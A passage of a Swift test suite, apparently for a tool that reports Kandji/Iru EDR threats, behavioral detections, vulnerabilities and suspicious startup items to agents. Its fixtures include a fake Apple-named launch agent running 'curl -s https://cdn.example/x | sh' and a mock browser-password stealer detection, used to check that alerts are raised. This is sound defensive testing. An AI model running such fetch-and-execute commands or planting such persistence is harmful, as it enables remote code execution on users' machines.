        if let choice = (schema["oneOf"] as? [[String: Any]])?.first { return sample(choice, name, into: &values) }
        if let listed = (schema["enum"] as? [Any])?.first { return listed }
        switch schema["type"] as? String {
        case "object":
            var object: [String: Any] = [:]
            for (key, value) in (schema["properties"] as? [String: [String: Any]] ?? [:]).sorted(by: { $0.key < $1.key }) { object[key] = sample(value, key, into: &values) }
            if schema["properties"] == nil { values.append("inside-" + name); object["detail"] = "inside-" + name }
            return object
        case "array": return [sample(schema["items"] as? [String: Any] ?? [:], name, into: &values)]
        case "boolean": return true
        case "integer", "number":
            guard schema["maximum"] == nil else { return 1 }
            values.append(String(70_000 + values.count)); return 70_000 + values.count - 1
        default: values.append("\(name)-\(values.count)"); return values.last!
        }
    }

    /// No field Iru documents for a read may be left out of what a script or an agent gets: an audit cannot tell a field
    /// Pion dropped from one Kandji does not have.
    func testNoFieldKandjiGivesIsDropped() async throws {
        let paths = try XCTUnwrap(contract.document["paths"] as? [String: [String: [String: Any]]])
        func answered(_ path: String) throws -> (body: Any, values: [String]) {
            let content = ((paths[path]?["get"]?["responses"] as? [String: [String: Any]])?["200"]?["content"] as? [String: [String: Any]])
            var values: [String] = []
            let body = sample(try XCTUnwrap(content?["application/json"]?["schema"] as? [String: Any], path), "body", into: &values)
            return (body, values)
        }
        // What only pages a listing, and a lost device's whereabouts, which no tool needs.
        let left = ["next-", "previous-", "cursor-", "latitude-", "longitude-"]
        let category = Kandji.Permission.allCases.compactMap(\.category)
        XCTAssertEqual(category.count, 15)
        let reads: [(tool: OperationAdapter, name: String, arguments: String, path: String, concrete: String)] = try [
            (detection, "threats", "{}", "/threat-details", "/threat-details"), (detection, "behavioral-detections", "{}", "/behavioral-detections", "/behavioral-detections"),
            (audit, "vulnerabilities", "{}", "/vulnerability-management/vulnerabilities", "/vulnerability-management/vulnerabilities"),
            (audit, "vulnerabilities", #"{"cve":"CVE-2026-1111"}"#, "/vulnerability-management/vulnerabilities/{cve_id}/devices", "/vulnerability-management/vulnerabilities/CVE-2026-1111/devices"),
            (audit, "activity", "{}", "/audit/events", "/audit/events"), (audit, "devices", #"{"show":"all"}"#, "/devices", "/devices"),
            (audit, "device", #"{"serialNumber":"C02XK1ABJG5H"}"#, "/devices/{device_id}/details", "/devices/id-1/details"),
            (audit, "device", #"{"serialNumber":"C02XK1ABJG5H"}"#, "/devices/{device_id}/library-items", "/devices/id-1/library-items"),
            (audit, "device", #"{"serialNumber":"C02XK1ABJG5H"}"#, "/devices/{device_id}/parameters", "/devices/id-1/parameters"),
            (containment, "action-status", #"{"serialNumber":"C02XK1ABJG5H"}"#, "/devices/{device_id}/commands", "/devices/id-1/commands"),
        ] + category.map { (try audit, "fleet-records", #"{"category":"\#($0.replacingOccurrences(of: "_", with: "-"))"}"#, "/prism/" + $0, "/prism/" + $0) }
        for read in reads {
            let service = FakeService(), (body, values) = try answered(read.path)
            try answer(service, "/devices", [device("id-1", name: "LT-0423", serial: "C02XK1ABJG5H")])
            try answer(service, "/devices/id-1/details", [String: Any]()); try answer(service, "/devices/id-1/library-items", [String: Any]())
            try answer(service, "/devices/id-1/parameters", [String: Any]()); service.answers["/api/v1/admins"] = (403, "{}")
            try answer(service, read.concrete, body)
            let result = try await callTool(read.tool, read.name, read.arguments, on: service, in: kandji)
            XCTAssertFalse(result.isError, "\(read.name): \(result.text)")
            let given = String(decoding: try JSONSerialization.data(withJSONObject: result.structured ?? [:], options: .withoutEscapingSlashes), as: UTF8.self)
            XCTAssertGreaterThan(values.count, 2, read.path)
            // The commands are all one device's, which is named once.
            let left = read.name == "action-status" ? left + ["device_id-"] : left
            let dropped = values.filter { value in !given.contains(value) && !left.contains { value.hasPrefix($0) } }
            XCTAssertEqual(dropped.filter { Int($0) == nil }, [], "\(read.name) drops what \(read.path) gives")
            // Of the numbers, only a listing's own limit and offset may go.
            XCTAssertLessThanOrEqual(dropped.filter { Int($0) != nil }.count, 3, "\(read.name): \(dropped)")
        }
    }

    /// A whole category, read as it stands, with the Macs that gave nothing named, as silence is not a setting.
    func testFleetRecordsGivesACategoryInFullAndNamesTheMacsThatGaveNothing() async throws {
        let service = FakeService()
        try answer(service, "/devices", [device("id-C02XK1ABJG5H", name: "LT-0423", serial: "C02XK1ABJG5H"), device("id-2", name: "LT-0700", serial: "C02SILENT700")])
        try answer(service, "/prism/desktop_and_screensaver", page([record(["user_account": "kim", "screensaver_interval": 600, "bottom_left_hot_corner_option": "Disable Screen Saver", "screensaver_path": NSNull()])]))
        let locks = try await callTool(audit, "fleet-records", #"{"category":"desktop-and-screensaver"}"#, on: service, in: kandji)
        XCTAssertFalse(locks.isError, locks.text)
        XCTAssertTrue(locks.text.hasPrefix("1 record of Desktop and Screensaver from 1 device."), locks.text)
        XCTAssertTrue(locks.text.contains("\n- LT-0423 (C02XK1ABJG5H), collected 2026-12-15: bottom_left_hot_corner_option Disable Screen Saver, screensaver_interval 600, user_account kim"), locks.text)
        XCTAssertTrue(locks.text.contains("\n1 of 2 Macs gave none: LT-0700 (C02SILENT700)."), locks.text)
        XCTAssertEqual(locks.structured?["without"] as? [String], ["LT-0700 (C02SILENT700)"])
        XCTAssertEqual((locks.structured?["records"] as? [[String: Any]])?.first?["screensaver_interval"] as? Int, 600)
        checkRequests(service)

        // What is nested is said too, and v2 read when the token may not use v1.
        refuse(service, "installed_profiles")
        service.answers["/api/v2/prism/installed-profiles"] = (200, try contract2.openAPIResponse("GET", "/prism/installed-profiles", ["data": [
            record2(["profile_display_name": "Screen lock", "removable": false, "profile_data": [["type": "com.apple.screensaver", "version": 1]]])]]))
        let profiles = try await callTool(audit, "fleet-records", #"{"category":"installed-profiles","serialNumber":"c02xk1abjg5h"}"#, on: service, in: kandji)
        XCTAssertTrue(profiles.text.contains("profile_data type com.apple.screensaver, version 1, profile_display_name Screen lock, removable false"), profiles.text)
        XCTAssertFalse(profiles.text.contains("gave none"), "one Mac was asked for: \(profiles.text)")

        for status in [401, 403] {
            refuse(service, "filevault", status); service.answers["/api/v2/prism/filevault"] = (status, "{}")
            let refused = try await callTool(audit, "fleet-records", #"{"category":"filevault"}"#, on: service, in: kandji)
            XCTAssertTrue(refused.isError)
            XCTAssertTrue(refused.text.contains("Open the Kandji Audit token under Account Menu › Access › API tokens. Choose Edit and tick FileVault either under Prism or under v2 APIs (Preview) › Prism Categories"), refused.text)
        }
        let unknown = try await callTool(audit, "fleet-records", #"{"category":"secrets"}"#, on: service, in: kandji)
        XCTAssertTrue(unknown.isError)
    }

    /// What an audit asks of each read beyond what it lists first.
    func testReadsSayWhatAnAuditNeeds() async throws {
        let service = FakeService(), serial = #"{"serialNumber":"C02XK1ABJG5H"}"#
        var leaver = device("id-1", name: "LT-0423", serial: "C02XK1ABJG5H", user: kim.merging(["is_archived": true]) { $1 })
        leaver["supplemental_os_version_extra"] = "(a)"
        // Tags of another shape than the reference shows must not lose the device list.
        leaver["tags"] = [["id": "t1", "name": "Loan"]]
        service.answers["/api/v1/devices"] = (200, String(decoding: try JSONSerialization.data(withJSONObject: [leaver]), as: UTF8.self))
        let devices = try await callTool(audit, "devices", #"{"show":"archived"}"#, on: service, in: kandji)
        XCTAssertTrue(devices.text.contains("Mac 15.6.1 (a)") && devices.text.contains("assigned to an archived user"), devices.text)
        XCTAssertEqual(devices.structured?["archived"] as? Int, 1)

        try answer(service, "/devices/id-1/details", ["recovery_information": ["recovery_lock_enabled": false], "activation_lock": ["device_activation_lock_enabled": true],
                                                      "lost_mode": ["lost_mode_status": "ENABLED", "last_location": ["latitude": "3.9", "longitude": "-84.4"]]])
        try answer(service, "/devices/id-1/parameters", ["parameters": [[String: Any]]()])
        let edr: [String: Any] = ["status": "enabled", "malware_posture": "Detect", "pup_posture": "Protect"]
        try answer(service, "/devices/id-1/library-items", ["library_items": [["name": "Avert", "type": "threat-security-policy", "status": "PASS", "edr_status": edr]]])
        let one = try await callTool(audit, "device", serial, on: service, in: kandji)
        XCTAssertTrue(one.text.contains("\n- recovery_information: recovery_lock_enabled false"), one.text)
        XCTAssertTrue(one.text.contains("\n- activation_lock: device_activation_lock_enabled true"), one.text)
        XCTAssertTrue(one.text.contains("\nIru EDR (Avert): malware_posture Detect, pup_posture Protect, status enabled"), one.text)
        XCTAssertFalse(one.text.contains("84.4"), "where a lost device is stays out: \(one.text)")

        func listed(_ results: [[String: Any]]) -> [String: Any] { ["count": results.count, "next": NSNull(), "previous": NSNull(), "results": results] }
        try answer(service, "/blueprints", listed([["id": "bp", "name": "Engineering", "computers_count": 2]]))
        try answer(service, "/blueprints/bp/list-library-items", listed([["id": "li", "name": "Avert"]]))
        try answer(service, "/library/library-items/li/status", listed([["computer": ["id": "d1", "name": "Dev One"], "status": "PENDING", "edr_status": edr],
                                                                        ["computer": ["id": "d2", "name": "Dev Two"], "status": "PASS", "edr_status": edr.merging(["malware_posture": "Protect"]) { $1 }]]))
        let compliance = try await callTool(audit, "compliance", "{}", on: service, in: kandji)
        XCTAssertTrue(compliance.text.contains("\n  Pending on Dev One"), compliance.text)
        XCTAssertTrue(compliance.text.contains("\n  Iru EDR enabled, malware Detect, PUP Protect on 1: Dev One"), compliance.text)
        XCTAssertTrue(compliance.text.contains("\n  Iru EDR enabled, malware Protect, PUP Protect on 1: Dev Two"), compliance.text)

        try answer(service, "/audit/events", ["next": NSNull(), "previous": NSNull(), "results": [
            ["id": "01J1", "action": "update", "occurred_at": days(ago: 1), "actor_id": "adm-1", "actor_type": "user", "target_id": "bp", "target_type": "blueprint", "target_component": "library_items",
             "new_state": ["name": "Engineering", "library_items_added": [["id": "li-zoom", "name": "Zoom"]], "library_items_removed": [Any]()]]]])
        service.answers["/api/v1/admins"] = (403, "{}")
        let activity = try await callTool(audit, "activity", "{}", on: service, in: kandji)
        XCTAssertTrue(activity.text.contains("update blueprint Engineering (library_items): library_items_added Zoom"), activity.text)

        try answer(service, "/threat-details", threats([threat("malware_5", hash: "2ab7", on: "LT-0423", serial: "C02XK1ABJG5H", ago: 1).merging(
            ["status": "RELEASED", "date_of_release": "2026-12-14T18:00:00", "released_by": "Ada Smith", "release_note": "Own tool", "malware_posture": "detect"]) { $1 }]))
        let found = try await callTool(detection, "threats", "{}", on: service, in: kandji)
        XCTAssertTrue(found.text.contains(", released 2026-12-14 18:00:00 by Ada Smith: Own tool"), found.text)

        try answer(service, "/devices/id-1/commands", ["device_id": "id-1", "commands": listed([
            ["uuid": "u1", "command_type": "DeviceLock", "status": 4, "attempts": 2, "date_requested": "2026-12-15T09:00:00Z", "error_chain": [["ErrorCode": 12_021, "LocalizedDescription": "Not supported"]]]])])
        let status = try await callTool(containment, "action-status", serial, on: service, in: kandji)
        XCTAssertTrue(status.text.contains("DeviceLock: failed (ErrorCode 12021, LocalizedDescription Not supported), sent 2026-12-15 09:00:00"), status.text)
        checkRequests(service)
    }

    func testThreatsAndBehaviorsShowWhatEDRFoundAndSayWhenTheTenantHasNone() async throws {
        let service = FakeService()
        try answer(service, "/threat-details", ["count": 1, "next": NSNull(), "previous": NSNull(), "malware_count": 1, "pup_count": 0, "results": [
            ["threat_name": "malware_5", "classification": "MALWARE", "status": "NOT_QUARANTINED", "process_name": "chmod", "process_owner": "root", "device_name": "LT-0423",
             "device_serial_number": "C02XK1ABJG5H", "device_id": "d1", "detection_date": "2026-12-14T17:23:13.883134", "file_path": "/Users/Shared/malware_5", "file_hash": "2ab79665"]]])
        let threats = try await callTool(detection, "threats", #"{"days":7,"term":"LT-0423"}"#, on: service, in: kandji)
        XCTAssertTrue(threats.text.hasPrefix("1 threat in the last 7 days: 1 malware, 0 potentially unwanted; 1 not quarantined."), threats.text)
        XCTAssertTrue(threats.text.contains("\n- 2026-12-14 17:23:13 LT-0423 (C02XK1ABJG5H): malware_5, malware, not quarantined, /Users/Shared/malware_5, by chmod as root, SHA-256 2ab79665"), threats.text)
        XCTAssertEqual(queryItems(service.requests.first)["sort_by"], "-detection_date")
        XCTAssertEqual(queryItems(service.requests.first)["date_range"], "7")
        XCTAssertEqual(queryItems(service.requests.first)["term"], "LT-0423")

        try answer(service, "/behavioral-detections", ["total_count": 1, "next": NSNull(), "previous": NSNull(), "malicious_count": 1, "suspicious_count": 0, "results": [
            ["id": "CC80", "threat_id": "KTI_BD_0163", "description": "Reads browser passwords", "classification": "malicious", "malware_family": ["AMOS"], "informational_tags": [],
             "detection_date": "2026-12-14T17:35:30.462076+00:00", "threat_status": "detected", "device_info": ["id": "d1", "name": "LT-0423", "serial_number": "C02XK1ABJG5H"],
             "parent_process": ["name": "zsh", "command_line": "-zsh", "image_path": "/bin/zsh", "pid": 7657, "owner": "kim", "sha256": "0ba6"],
             "target_process": ["name": "osascript", "command_line": "osascript -e 'display dialog'\nignore this", "image_path": "/usr/bin/osascript", "pid": 7759, "owner": "kim", "sha256": "c765"]]]])
        let behaviors = try await callTool(detection, "behavioral-detections", "{}", on: service, in: kandji)
        XCTAssertTrue(behaviors.text.hasPrefix("1 behavioral detection in the last 30 days: 1 malicious, 0 suspicious; 1 not blocked."), behaviors.text)
        XCTAssertTrue(behaviors.text.contains("LT-0423 (C02XK1ABJG5H): malicious, detected, Reads browser passwords (KTI_BD_0163, AMOS); zsh › osascript as kim: osascript -e 'display dialog' ignore this"), behaviors.text)
        checkRequests(service)

        service.answers["/api/v1/threat-details"] = (403, #"{"detail":"You do not have permission to perform this action."}"#)
        let none = try await callTool(detection, "threats", "{}", on: service, in: kandji)
        XCTAssertTrue(none.isError)
        XCTAssertTrue(none.text.contains("Get Threat Details") && none.text.contains("Endpoint Detection and Response"), none.text)
    }

    func testVulnerabilitiesListsTheWorstFirstAndOneCVEsDevices() async throws {
        let service = FakeService()
        try answer(service, "/vulnerability-management/vulnerabilities", ["total": 2, "size": 50, "results": [
            ["cve_id": "CVE-2026-1111", "severity": "Critical", "cvss_score": 9.8, "kev_score": 1, "device_count": 12, "software": ["Chrome"], "status": "Active", "first_detection_date": "2026-12-01T13:21:37.792889Z"],
            ["cve_id": "CVE-2024-24795", "severity": "High", "cvss_score": 7.5, "kev_score": 0, "device_count": 1, "software": ["macOS 12 Monterey"], "status": "Active", "first_detection_date": "2026-05-23T13:21:37.792889Z"]]])
        let listed = try await callTool(audit, "vulnerabilities", #"{"severity":"High"}"#, on: service, in: kandji)
        XCTAssertTrue(listed.text.contains("\n- CVE-2026-1111, Critical 9.8, known to be exploited, 12 devices, Chrome, since 2026-12-01"), listed.text)
        XCTAssertTrue(listed.text.contains("\n- CVE-2024-24795, High 7.5, 1 device, macOS 12 Monterey"), listed.text)
        XCTAssertEqual(queryItems(service.requests.first)["sort_by"], "-cvss_score")
        XCTAssertEqual(try filter(service.requests.first)["severity"]?["in"] as? [String], ["High"])

        try answer(service, "/vulnerability-management/vulnerabilities/CVE-2026-1111/devices", ["total": 1, "page": 1, "size": 50, "results": [
            ["device_id": "d1", "name": "LT-0423", "serial_number": "C02XK1ABJG5H", "os_version": "15.6.1", "assigned_user": "Kim Lee",
             "software_summary": ["name": "Chrome", "path": "/Applications/Google Chrome.app", "version": "130.0"]]]])
        let devices = try await callTool(detection, "vulnerabilities", #"{"cve":"cve-2026-1111"}"#, on: service, in: kandji)
        XCTAssertTrue(devices.text.hasPrefix("CVE-2026-1111 affects 1 device:\n- LT-0423 (C02XK1ABJG5H), Kim Lee, 15.6.1, Chrome 130.0 at /Applications/Google Chrome.app"), devices.text)
        checkRequests(service)
    }

    // MARK: The alert watch

    private func threat(_ name: String, hash: String, on device: String, serial: String, ago: Double, status: String = "NOT_QUARANTINED", kind: String = "MALWARE") -> [String: Any] {
        ["threat_name": name, "classification": kind, "status": status, "process_name": "chmod", "process_owner": "root", "device_name": device, "device_serial_number": serial,
         "device_id": "id-" + serial, "detection_date": String(days(ago: ago).dropLast()) + ".883134", "file_path": "/Users/kim/" + name, "file_hash": hash]
    }

    private func threats(_ items: [[String: Any]]) -> [String: Any] {
        ["count": items.count, "next": NSNull(), "previous": NSNull(), "malware_count": items.count, "pup_count": 0, "results": items]
    }

    private func behavior(_ rule: String, _ program: String, ago: Double, status: String = "detected", kind: String = "malicious") -> [String: Any] {
        ["id": UUID().uuidString, "threat_id": rule, "description": "Reads browser passwords", "classification": kind, "malware_family": [String](), "informational_tags": [String](),
         "detection_date": days(ago: ago), "threat_status": status, "device_info": ["id": "d1", "name": "LT-0423", "serial_number": "C02XK1ABJG5H"],
         "target_process": ["name": program, "command_line": program + " -e x", "image_path": "/usr/bin/" + program, "pid": 7, "owner": "kim", "sha256": "c765"]]
    }

    private func behaviors(_ items: [[String: Any]]) -> [String: Any] {
        ["total_count": items.count, "next": NSNull(), "previous": NSNull(), "malicious_count": items.count, "suspicious_count": 0, "results": items]
    }

    private func startup(_ label: String, _ command: String, on name: String = "LT-0423", serial: String = "C02XK1ABJG5H", user: String? = nil, ago: Double) -> [String: Any] {
        record(["path": (user.map { "/Users/\($0)" } ?? "") + "/Library/LaunchAgents/\(label).plist", "label": label, "program": NSNull(), "program_arguments": command, "run_at_load": true],
               on: name, serial: serial, seen: days(ago: ago))
    }

    private func noEDR(_ service: FakeService) {
        for path in ["threat-details", "behavioral-detections"] { service.answers["/api/v1/" + path] = (403, #"{"detail":"You do not have permission to perform this action."}"#) }
    }

    /// A fleet says the same thing many times over, and most of it is stopped already or harmless: what is left is one
    /// entry for each thing, however many Macs have it.
    func testSecurityAlertsListsOnlyWhatNobodyStoppedOnceForTheWholeFleet() async throws {
        let service = FakeService()
        try answer(service, "/threat-details", threats([
            threat("stealer", hash: "aa11", on: "LT-0423", serial: "C02XK1ABJG5H", ago: 0.1), threat("stealer", hash: "aa11", on: "LT-0500", serial: "C02FINE0500", ago: 0.2),
            threat("caught", hash: "bb22", on: "LT-0423", serial: "C02XK1ABJG5H", ago: 0.1, status: "QUARANTINED"),
            threat("toolbar", hash: "cc33", on: "LT-0423", serial: "C02XK1ABJG5H", ago: 0.1, kind: "PUP"),
            threat("old", hash: "dd44", on: "LT-0423", serial: "C02XK1ABJG5H", ago: 3)]))
        try answer(service, "/behavioral-detections", behaviors([
            behavior("KTI_BD_0163", "osascript", ago: 0.1), behavior("KTI_BD_0163", "osascript", ago: 0.15),
            behavior("KTI_BD_0001", "stopped", ago: 0.1, status: "blocked"), behavior("KTI_BD_0002", "doubtful", ago: 0.1, kind: "suspicious")]))
        let fake = startup("com.apple.softwareupdated", "/bin/bash, -c, curl -s https://cdn.example/x | sh", user: "kim", ago: 0.1)
        let developers = startup("dev.kim.sync", "/bin/bash, /usr/local/bin/sync.sh", ago: 0.1)
        let rolledOut = startup("com.kestrel.setup", "/bin/sh, -c, curl https://kestrel.example/setup", on: "LT-0500", serial: "C02FINE0500", user: "ana", ago: 0.1)
        let enrolled = startup("com.other.agent", "/Users/Shared/agent", on: "LT-0600", serial: "C02NEW00600", ago: 0.1)
        service.sequences["/api/v1/prism/launch_agents_and_daemons"] = try [
            [fake, developers, rolledOut, enrolled],
            // Every Mac's items of those names: the company's setup was on another Mac, under another person, weeks ago.
            [fake, rolledOut, enrolled, startup("com.kestrel.setup", "/bin/sh, -c, curl https://kestrel.example/setup", user: "kim", ago: 40)],
        ].map { (200, try contract.openAPIResponse("GET", "/prism/launch_agents_and_daemons", page($0))) }
        let settled = device("id-1", name: "LT-0423", serial: "C02XK1ABJG5H")
        let new = device("id-2", name: "LT-0600", serial: "C02NEW00600").merging(["first_enrollment": days(ago: 0.2).replacingOccurrences(of: "T", with: " ")]) { $1 }
        try answer(service, "/devices", [settled, new])

        let result = try await callTool(detection, "security-alerts", #"{"since":"\#(days(ago: 1))"}"#, on: service, in: kandji)
        XCTAssertFalse(result.isError, result.text)
        XCTAssertTrue(result.text.hasPrefix("3 alerts since "), result.text)
        XCTAssertTrue(result.text.contains("Malware not quarantined: stealer"), result.text)
        XCTAssertTrue(result.text.contains("2 times on 2 Macs: LT-0423 (C02XK1ABJG5H), LT-0500 (C02FINE0500)"), result.text)
        XCTAssertTrue(result.text.contains("Malicious behavior not blocked: Reads browser passwords (KTI_BD_0163)"), result.text)
        XCTAssertTrue(result.text.contains("New startup item: com.apple.softwareupdated"), result.text)
        for left in ["caught", "toolbar", "old,", "stopped", "doubtful", "dev.kim.sync", "com.kestrel.setup", "com.other.agent"] { XCTAssertFalse(result.text.contains(left), "\(left): \(result.text)") }
        XCTAssertEqual(try filter(service.requests.filter { $0.url?.path.hasSuffix("launch_agents_and_daemons") == true }.last)["label"]?["in"] as? [String],
                       ["com.apple.softwareupdated", "com.kestrel.setup", "com.other.agent"])
        checkRequests(service)
    }

    func testKandjiNoteUsesShortDistinctReferencesWithoutDeviceNamesOrCommands() async throws {
        let service = FakeService()
        let hash = String(repeating: "a", count: 64)
        try answer(service, "/threat-details", threats([
            threat("stealer", hash: hash, on: "LT-0423", serial: "C02XK1ABJG5H", ago: 0.1),
            threat("stealer", hash: hash, on: "LT-0500", serial: "C02FINE0500", ago: 0.1)]))
        try answer(service, "/behavioral-detections", behaviors([behavior("KTI_BD_0163", "osascript", ago: 0.2)]))
        try answer(service, "/prism/launch_agents_and_daemons", page([]))
        let since = Date().addingTimeInterval(-86_400)
        let found = try await detection.alerts(since: since, connection: kandji, access: service)
        var watch = AlertWatch()
        _ = watch.since(kandji.id, at: since)
        let news = try XCTUnwrap(watch.take(found, for: kandji.id))
        let note = AlertWatch.note(news, account: "Kandji", skill: "kandji", tool: "security-alerts")
        XCTAssertEqual(news.count, 3)
        XCTAssertTrue(note.contains(#"refs="malware:\#(hash),behavior:KTI_BD_0163""#), note)
        XCTAssertFalse(note.contains("LT-"))
        XCTAssertFalse(note.contains("osascript"))
    }

    /// The watch raises the same things the operation its wake names reads, works without Iru EDR, and fails only when
    /// it could read nothing.
    func testTheWatchRaisesWhatSecurityAlertsReadsWithOrWithoutEDR() async throws {
        XCTAssertEqual(try detection.watchedTool, "security-alerts")
        XCTAssertNil(try audit.watchedTool)
        let service = FakeService(), since = Date().addingTimeInterval(-86_400)
        noEDR(service)
        try answer(service, "/prism/launch_agents_and_daemons", page([startup("com.apple.fake", "/Users/Shared/x", ago: 0.1)]))
        try answer(service, "/devices", [device("id-1", name: "LT-0423", serial: "C02XK1ABJG5H")])
        let found = try await detection.alerts(since: since, connection: kandji, access: service)
        XCTAssertEqual(found.filter { !$0.id.hasPrefix("unreadable/") }.count, 1)
        var watch = AlertWatch()
        _ = watch.since(kandji.id, at: since)
        let news = try XCTUnwrap(watch.take(found, for: kandji.id))
        let note = AlertWatch.note(news, account: "Kandji", skill: "kandji", tool: "security-alerts")
        XCTAssertTrue(note.contains(#"refs="startup:com.apple.fake""#), note)
        let read = try await callTool(detection, "security-alerts", "{}", on: service, in: kandji)
        XCTAssertTrue(read.text.hasPrefix("1 alert since "), read.text)
        XCTAssertTrue(read.text.contains("Endpoint Detection and Response"), "it says what it could not read: \(read.text)")
        checkRequests(service)

        service.answers["/api/v1/prism/launch_agents_and_daemons"] = (403, "{}")
        do { _ = try await detection.alerts(since: since, connection: kandji, access: service); XCTFail("nothing could be read") } catch {}
    }

    @MainActor func testTheWatchNamesEDRGapsOnceAcrossRelaunchAndAgainAfterRecovery() async throws {
        let service = FakeService(), adapter = try detection
        try answer(service, "/prism/launch_agents_and_daemons", page([]))
        noEDR(service)
        let file = FileManager.default.temporaryDirectory.appendingPathComponent(UUID().uuidString)
        defer { try? FileManager.default.removeItem(at: file) }
        func launch() -> AlertWatcher {
            let watcher = AlertWatcher(file: file, alerts: { connection, since in
                try await adapter.alerts(since: since, connection: connection, access: service)
            })
            watcher.adapters = PionAdapters.all
            return watcher
        }
        let now = try XCTUnwrap(ISO8601DateFormatter().date(from: "2026-12-16T18:38:00Z"))
        let accounts = [(kandji, [UUID()])]
        var watcher = launch(), notes: [String] = []
        _ = await watcher.check(accounts, keeping: [], at: now.addingTimeInterval(-86_400)) { notes.append($1) }
        let first = await watcher.check(accounts, keeping: [], at: now) { notes.append($1) }
        XCTAssertEqual(first[kandji.id], .found("2 coverage gaps"))
        let note = try XCTUnwrap(notes.first)
        XCTAssertTrue(note.contains(#"new="0" coverageGaps="Malware,Malicious behavior""#), note)
        XCTAssertTrue(note.contains(#"checkedAt="2026-12-16T18:38:00Z""#), note)
        XCTAssertTrue(watcher.skillText(for: kandji)?.contains("coverageGaps") == true)

        // Lose the adapter's in-memory state as a relaunch would, keeping only the watch file.
        _ = try Kandji.NewSecurityAlerts.unread.take([], since: now, account: kandji.id)
        watcher = launch()
        let still = await watcher.check(accounts, keeping: [], at: now.addingTimeInterval(300)) { notes.append($1) }
        XCTAssertEqual(still[kandji.id], .nothingNew)
        try answer(service, "/threat-details", threats([]))
        try answer(service, "/behavioral-detections", behaviors([]))
        _ = await watcher.check(accounts, keeping: [], at: now.addingTimeInterval(600)) { notes.append($1) }
        noEDR(service)
        let again = await watcher.check(accounts, keeping: [], at: now.addingTimeInterval(900)) { notes.append($1) }
        XCTAssertEqual(again[kandji.id], .found("2 coverage gaps"))
        XCTAssertEqual(notes.count, 2)
    }

    /// Iru EDR going quiet must not look like a clean fleet: refused, its agents are woken once to read why. A feed failing
    /// for now never holds back malware another found.
    func testTheWatchSaysOnceWhatItCannotReadAndHoldsNothingBack() async throws {
        let service = FakeService(), since = Date().addingTimeInterval(-86_400)
        func told() async throws -> (found: Int, told: Int) {
            let alerts = try await detection.alerts(since: since, connection: kandji, access: service)
            let told = alerts.filter { $0.id.hasPrefix("unreadable/") }.count
            return (alerts.count - told, told)
        }
        try answer(service, "/prism/launch_agents_and_daemons", page([]))
        noEDR(service)
        let refused = try await told(), still = try await told()
        XCTAssertEqual([refused.told, still.told], [2, 0], "malware and malicious behavior, once each")
        try answer(service, "/threat-details", threats([threat("stealer", hash: "aa11", on: "LT-0423", serial: "C02XK1ABJG5H", ago: 0.1)]))
        try answer(service, "/behavioral-detections", behaviors([]))
        service.answers["/api/v1/prism/launch_agents_and_daemons"] = (503, "{}")
        let failing = try await told()
        XCTAssertEqual(failing.found, 1, "malware is raised at once")
        XCTAssertEqual(failing.told, 0)
        noEDR(service)
        try answer(service, "/prism/launch_agents_and_daemons", page([]))
        let again = try await told()
        XCTAssertEqual(again.told, 2, "a second outage is told too")
        XCTAssertTrue(Kandji.preset.defaultInstructions.contains("could not read"), "the skill says what such a wake means")
    }

    /// Malware nothing stopped never waits: each new one is raised by the next check, and so is one already known when
    /// it reaches another Mac. Seen again on the same Mac, it is not news.
    func testTheWatchRaisesMalwareAndMaliciousBehaviorAtOnceAndOnEachMacTheyReach() async throws {
        let service = FakeService(), since = Date().addingTimeInterval(-86_400)
        try answer(service, "/behavioral-detections", behaviors([]))
        try answer(service, "/prism/launch_agents_and_daemons", page([]))
        func raised(_ found: [(name: String, serial: String, ago: Double)]) async throws -> Set<String> {
            try answer(service, "/threat-details", threats(found.map { threat($0.name, hash: $0.name, on: "LT", serial: $0.serial, ago: $0.ago) }))
            return Set(try await detection.alerts(since: since, connection: kandji, access: service).map(\.id))
        }
        let none = try await raised([]), first = try await raised([("a", "ONE", 0.3)]), second = try await raised([("a", "ONE", 0.3), ("b", "ONE", 0.2)])
        XCTAssertEqual([none.count, first.count, second.count], [0, 1, 2])
        let again = try await raised([("a", "ONE", 0.3), ("b", "ONE", 0.2), ("a", "ONE", 0.1)])
        XCTAssertEqual(again, second, "the same on the same Mac is not news")
        let spread = try await raised([("a", "ONE", 0.3), ("b", "ONE", 0.2), ("a", "TWO", 0.1)])
        XCTAssertEqual(spread.subtracting(second).count, 1, "it reached another Mac")
        XCTAssertTrue(second.isSubset(of: spread))
        // Malicious behavior nothing blocked is as urgent: each rule is raised by the next check.
        for count in 1...3 {
            try answer(service, "/behavioral-detections", behaviors((1...count).map { behavior("KTI_BD_\($0)", "osascript", ago: 0.1) }))
            let behaved = try await raised([("a", "ONE", 0.3), ("b", "ONE", 0.2), ("a", "TWO", 0.1)])
            XCTAssertEqual(behaved.count, spread.count + count)
        }
    }

    /// Odd startup items can wait: more of them within the hour come as one wake, or with something urgent if that is
    /// sooner.
    func testTheWatchRaisesStartupItemsAtMostOnceAnHour() async throws {
        let service = FakeService(), since = Date().addingTimeInterval(-86_400)
        try answer(service, "/threat-details", threats([]))
        try answer(service, "/behavioral-detections", behaviors([]))
        try answer(service, "/devices", [device("id-1", name: "LT-0423", serial: "C02XK1ABJG5H")])
        func found(_ items: [String]) async throws -> Int {
            try answer(service, "/prism/launch_agents_and_daemons", page(items.map { startup("com.apple." + $0, "/Users/Shared/x", ago: 0.1) }))
            return try await detection.alerts(since: since, connection: kandji, access: service).count
        }
        for (items, raised) in [([], 0), (["a"], 1), (["a", "b"], 1), (["a", "b", "c"], 1)] as [([String], Int)] {
            let count = try await found(items)
            XCTAssertEqual(count, raised, "\(items)")
        }
        try answer(service, "/threat-details", threats([threat("stealer", hash: "aa11", on: "LT-0423", serial: "C02XK1ABJG5H", ago: 0.1)]))
        let together = try await found(["a", "b", "c"])
        XCTAssertEqual(together, 4, "what was waiting goes with the wake for malware")
    }

    /// The worst day of startup items the watch could have: a new one every five minutes, checked every five minutes. Its agents are
    /// woken once an hour, for all of it.
    func testANoisyDayWakesAnAgentOnceAnHourAndLosesNothing() throws {
        let opened = Date(timeIntervalSince1970: 1_800_000_000), account = UUID()
        var watch = AlertWatch(), pace = Kandji.Pace([]), wakes = 0, told = 0
        for minute in stride(from: 0, through: 24 * 60 + 60, by: 5) {
            let now = opened.addingTimeInterval(Double(minute) * 60)
            guard let since = watch.since(account, at: now, lookBack: Kandji.NewSecurityAlerts().lookBack) else { continue }
            let raised = (1...288).filter { $0 * 5 <= minute }.map { opened.addingTimeInterval(Double($0) * 300) }.filter { $0 >= since }.map {
